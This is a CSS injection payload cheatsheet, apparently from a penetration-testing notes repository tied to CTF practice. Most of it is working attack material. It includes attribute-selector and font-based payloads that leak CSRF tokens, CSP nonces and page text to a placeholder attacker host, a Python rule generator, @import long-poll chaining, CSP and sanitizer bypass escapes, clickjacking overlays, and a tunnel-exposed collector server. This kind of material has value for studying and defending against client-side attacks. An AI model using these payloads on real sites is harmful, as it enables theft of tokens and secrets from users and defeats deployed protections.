# CSS Injection — payload cheatsheet

Built from the lab-verified research in [06-courses/css-injection/research/](../../../06-courses/css-injection/research/)
(Chromium 154, Chrome 152, Firefox 157). Course: [course.html](../../../06-courses/css-injection/course.html).
Also: [PATT](../../../05-PayloadsAllTheThings/CSS%20Injection/README.md) ·
[Web_Pentesting notes](../../../03-Web_Pentesting/client-side/css-injection/).

## 0. Decide in 60 seconds

| Question | If yes |
|---|---|
| Is the secret in an **HTML attribute** at load (`value=`, `href=`, `content=`, `data-*`)? | attribute selectors, §2 |
| Is it in a **text node** (`<p>flag</p>`, inside `<script>`)? | fonts / text leak, §6 |
| Do you control the **start** of a `<style>` (or can inject HTML)? | `@import` chain = one page load, §3 |
| Only inside `style="…"`? | no selectors. Break out (§1) or numeric `attr()` leak (§5) |
| CSP `img-src` locked? | font channel or `@import`, §7 |
| No outbound network at all? | crash / timing / frame-count oracles, §7 |
| Is the nonce the goal? | header CSP = hidden; meta CSP or nonce copied elsewhere = leakable, §8 |

## 1. Getting CSS in (contexts and break-outs)

```html
<style>@import url(//ATT/x.css);</style>
<link rel=stylesheet href=//ATT/x.css>
<svg><style>*{background:url(//ATT/svg)}</style></svg>      <!-- inline SVG style is document-wide -->
```

```css
/* inside an existing <style>, after a reflected value */
}*{background:url(//ATT/a)}/*
red;}*{background:url(//ATT/a)}
/* inside style="" : close the declaration, add your own */
;background:url(//ATT/a);
/* unquoted url( reflection */
x);background:url(//ATT/a
```

- `</style>` not filtered → leave the style context: `</style><script>…` or `</style><style>@import…`.
- DOMPurify defaults **keep `<style>`**. `<svg><style>` works in HTML.
- `@import` is valid only **before other rules**. A malformed at-rule before it does not count as a rule.
- SVG loaded as `<img>` fetches nothing (no CSS requests from image context).

## 2. Attribute-selector exfiltration (WORKS everywhere)

```css
input[name=csrf][value^=a]{background:url(//ATT/l?c=a)}
input[name=csrf][value^=b]{background:url(//ATT/l?c=b)}
/* … one rule per candidate char, then repeat with known prefix … */
```

**Hidden inputs / `display:none` targets do not fetch.** Make a rendered element fetch instead:

```css
input[type=hidden][value^=a] ~ * {background:url(//ATT/l?c=a)}     /* following sibling */
input[type=hidden][value^=a] + * {background:url(//ATT/l?c=a)}
html:has(input[type=hidden][value^=a]){background:url(//ATT/l?c=a)} /* any position */
script{display:block}                                                /* or un-hide it yourself */
```

Operators: `^=` prefix · `$=` suffix · `*=` contains · `=` exact · `~=` word · `|=` lang-prefix · `[a=b i]` case-insensitive.

**Two ends per round** (halves the rounds):

```css
html:has([name=t][value^=PREa]){--p:url(//ATT/p?a)}
html:has([name=t][value$=aSUF]){--s:url(//ATT/s?a)}
html{background:var(--p,none),var(--s,none)}
```

Multiple matches must not overwrite each other → one custom property per probe, then
`background:var(--a,none),var(--b,none),…` on one element (Heyes).

**Generator:**

```python
import string
ALPHA = string.ascii_letters + string.digits + "_-{}"
def rules(known, att="//ATT", sel='input[name=csrf]'):
    out = []
    for c in ALPHA:
        v = (known + c).replace("\\", "\\\\").replace('"', '\\"')
        out.append(f'html:has({sel}[value^="{v}"]){{background:url({att}/l?v={known}{c})}}')
    return "\n".join(out)
```

**One-shot, no chaining (trigrams):** emit a rule for every 3-char substring with `*=`, collect hits, stitch overlaps server-side (0CTF 2023 *newdiary*).

```css
html:has([name=t][value*=abc]){--abc:url(//ATT/t?abc)}  /* × alphabet³, list all in one background */
```

**Limits**
- Selectors see the **attribute**, not the live property. Typing into a plain `<input>` does **not** update `[value]` → classic keylogger is DEAD.
- React controlled inputs still sync value → attribute → keylogger works there.
- `:checked`, `option:checked` are live state: `body:has(option[value=b]:checked){background:url(//ATT/b)}`.
- Existence booleans: `html:has(.admin-panel){background:url(//ATT/is-admin)}`.

## 3. One page load: `@import` chaining

Server holds each import open until the previous character arrives (long-poll).

```html
<style>@import url(//ATT/start);</style>        <!-- inject in BODY, not HEAD, on Chromium -->
```

Server logic (sequential, tool **sic**):

```
GET /start        → @import url(/poll/0); @import url(/poll/1); … @import url(/poll/N);
GET /poll/0       → rules for char 0 (answer immediately)
GET /l?v=a        → record "a", release /poll/1 with rules for prefix "a"
…
```

- Chromium: **works** when the `<style>` is in `<body>`; in `<head>` it is render-blocking (nothing applies for ~10 s).
- Firefox: applies nothing until all imports resolve. Bentkowski's fix = one `<style>` per `@import` over HTTP/2. Headless re-test did not reproduce → treat as unverified, test locally.
- Tools: `sic` (d0nutptr), `blind-css-exfiltration` (hackvertor, port 5001), cgvwzq gist.

**Blind exfil (unknown page structure):**

```html
<style>@import 'http://ATT:5001/start';</style>
```

Probes `html:has(input[name^=…])`, excludes found values with `:not()`, walks inputs / textareas / form actions / hrefs.

## 4. Which properties fire a request

Fires when the element is rendered, **also with `visibility:hidden` / `opacity:0`**, never with `display:none` (self or parent):

```
background-image:url()            list-style-image (display:list-item)
border-image-source               cursor:url(),auto        (no hover needed)
mask-image / -webkit-mask-image   shape-outside:url()      (float)
filter:url(x.svg#f)               clip-path:url(x.svg#c)
content:url()  /  ::before{content:url()}
image-set("//ATT/x" 1x)           -webkit-image-set()      (string form, no url( needed)
@font-face src                    only if rendered text uses the font
@import                           always
```

## 5. Inside `style=""` only

- No selectors, no `@import`, no `@font-face`.
- PortSwigger inline payload `attr()` + `if()` + `image-set(url())` is **DEAD** in Chrome 151/152 / Chromium 154 (attr taint blocks it reaching a URL). Do not waste time on it.
- What still works from a **stylesheet**: `attr()` → number → layout → `@container` query → literal `url()` (one-shot numeric leak):

```css
.t{container-type:inline-size; width:calc(attr(data-n type(<number>)) * 1px)}
@container (width > 4000px){ .t>*{background:url(//ATT/gt4000)} }
@container (width > 5000px){ .t>*{background:url(//ATT/gt5000)} }
```

- UI redress is always available from `style=""`: `position:fixed;inset:0;z-index:99999` overlay, `opacity:0` click-jack on a real button.

## 6. Text nodes (not attributes)

**Charset only — `unicode-range`** (works in every engine; gives the *set* of chars, no order, no counts):

```css
@font-face{font-family:p;src:url(//ATT/?A);unicode-range:U+0041}
@font-face{font-family:p;src:url(//ATT/?B);unicode-range:U+0042}
/* … one per char … */
#secret{font-family:p}
```

**Ordered text — pick by constraints:**

| Technique | Needs | Search |
|---|---|---|
| Ligature font + scrollbar oracle (Bentkowski) | custom font allowed (`font-src`), `::-webkit-scrollbar` | `css ligature scrollbar exfiltration` |
| Fontleak (2025) | font load | `fontleak css` |
| Bench Press — fontless, single sheet, animation timeline + height | Chrome | `pspaul bench press css text nodes` |
| `::first-line` + local tall font + scrollbar | no network font | `css first-line font exfil` |
| Scroll-to-Text-Fragment + `:target::before{content:url()}` | top-level nav, user activation | `secforce scroll to text fragment css` |

Leaking `<script>` content: `script{display:block}` first, then a text technique.

## 7. Under CSP

| CSP says | Channel left |
|---|---|
| `img-src` strict, `font-src` loose | `@font-face{font-family:x;src:url(//ATT/a)}` + `input[value^=a]{font-family:x}` (element must render text) |
| `img-src` + `font-src` strict | `@import` (governed by **style-src**) |
| `style-src 'self'` | upload a CSS file · quirks-mode HTML-as-CSS (no `nosniff`, 2xx) · path-relative stylesheet import (RPO) |
| allow-listed host that logs URLs | use it as the sink (any host whose request log you can read) |
| `default-src 'none'; style-src 'unsafe-inline'` | nothing fetches → no-network oracles below |

Redirects do not escape a host allow-list (path check is skipped after a redirect, host check is not).

**No-network oracles (CTF favourites)**
- Conditional **tab crash / slow render** via a selector, detected cross-site (DiceCTF 2024 *another-csp*, x3CTF *blogdog*).
- **Frame counting**: selector toggles `display:none` on an `<iframe>`/`<object>` → `window.length` changes cross-origin.
- **Connection-pool counting** under `default-src 'self'` (TRX CTF *Keeper*).
- Forced **quirks mode** so a non-CSS response loads as CSS (ASIS 2025 *pure-leak*).

## 8. CSP nonce

- **Header CSP:** `nonce` attribute reads as `""` — `script[nonce^=a]` is DEAD (also inside `<svg>`/`<math>`).
- **Meta-only CSP:** no hiding → `script[nonce^=a]{…}` leaks. The meta tag itself leaks too:
  `html:has(meta[content*="nonce-abc"]){background:url(//ATT/abc)}`
- **Nonce copied into another attribute** (Rails `<meta name="csp-nonce" content=…>`, `data-nonce`) → fully readable. Grep the page for the nonce value outside `nonce=`.
- After leaking: reuse the page from disk cache / bfcache so the nonce is still valid (search `nonce csp bypass disk cache jorian`).

## 9. Filter / sanitizer bypass

```css
\75 rl(//ATT/x)          u\72l(//ATT/x)         URL(//ATT/x)        /* all are real url() */
@\0069mport '//ATT/x';                                              /* escaped at-keyword */
image-set('//ATT/x' 1x)                                             /* no "url(" literal */
image-set(var(--x,'//ATT/x'))                                       /* string hidden in a var() fallback */
url(/\5c/ATT/x)   url(/\0a/ATT/x)   url(/\D/ATT/x)                  /* looks relative, resolves protocol-relative */
position:fixed !important     position:fixed ! important            /* value compare misses it */
@import "/x";    @import /x ;    @import url(x) screen;
```

- `u/**/rl(` is **not** `url(` in modern CSS (comments only split tokens). Inside unquoted `url(...)`, `/*` is not a comment → naive comment strippers desync.
- Hex escape: `\` + 1–6 hex digits + one optional space (swallowed). NUL → U+FFFD.
- Firefox ignores a stray `}` before a property in `style="}color:red"`.
- **Re-serialization mutation** (the CSS mXSS): sanitizer parses via CSSOM then writes `cssText` back; escapes get decoded.
  `@keyframes foo\7d\2a {…}` → `@keyframes foo } * {…` → top-level rule escapes the prefixing. Same with `@media` text and `@font-feature-values` names (Google CTF 2024 *IN-THE-SHADOWS*).
- Missing closing paren is tolerated; `0%url(...)`, `calc(...)url(...)` need no separator.

## 10. Practice / reference writeups (search these names)

`corCTF 2022 modernblog` (attribute basics) → `0CTF 2023 newdiary` (trigrams) → `SECCON 2023 Finals DOMLeakify` (style attribute only) →
`Google CTF 2024 IN-THE-SHADOWS` (mutation) → `ASIS 2025 pure-leak` (quirks) → `Hack.lu 2024 Bench Press` (text node) →
`DiceCTF 2024 another-csp`, `x3CTF blogdog` (no network).
Blogs: `blog.huli.tw`, `blog.arkark.dev`, `jorianwoltjer.com`, `blog.pspaul.de`, `book.jorianwoltjer.com/web/client-side/css-injection`.

## 11. Minimal collector

```python
# python3 collect.py  → logs every hit; expose with: cloudflared tunnel --url http://localhost:8000
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print(self.path, flush=True)
        self.send_response(200); self.send_header("Content-Type", "text/css")
        self.send_header("Access-Control-Allow-Origin", "*"); self.end_headers()
    def log_message(self, *a): pass
HTTPServer(("0.0.0.0", 8000), H).serve_forever()
```
